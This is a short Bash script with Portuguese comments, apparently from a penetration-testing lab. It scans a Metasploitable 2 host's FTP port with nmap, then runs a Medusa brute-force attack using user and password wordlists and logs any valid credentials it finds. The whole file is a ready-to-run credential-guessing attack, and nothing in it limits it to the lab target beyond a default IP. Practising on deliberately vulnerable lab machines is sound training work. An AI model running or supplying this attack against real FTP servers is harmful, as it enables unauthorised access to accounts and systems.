#!/bin/bash
# =============================================================================
# 01_ftp_bruteforce.sh
# Ataque de força bruta ao serviço FTP do Metasploitable 2 usando Medusa.
# Uso: ./01_ftp_bruteforce.sh <IP_DO_ALVO>
# Ambiente: laboratório isolado (rede host-only), VM Kali -> VM Metasploitable2
# =============================================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] 1. Descobrindo portas e serviço FTP em $ALVO"
nmap -p 21 -sV "$ALVO"

echo "[*] 2. Iniciando ataque de força bruta em FTP com Medusa"
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M ftp \
       -t 4 \
       -f \
       -O resultado_ftp.log

echo "[*] 3. Resultado salvo em resultado_ftp.log"
echo "[*] Concluído. Revise o log para ver credenciais válidas encontradas (SUCCESS)."
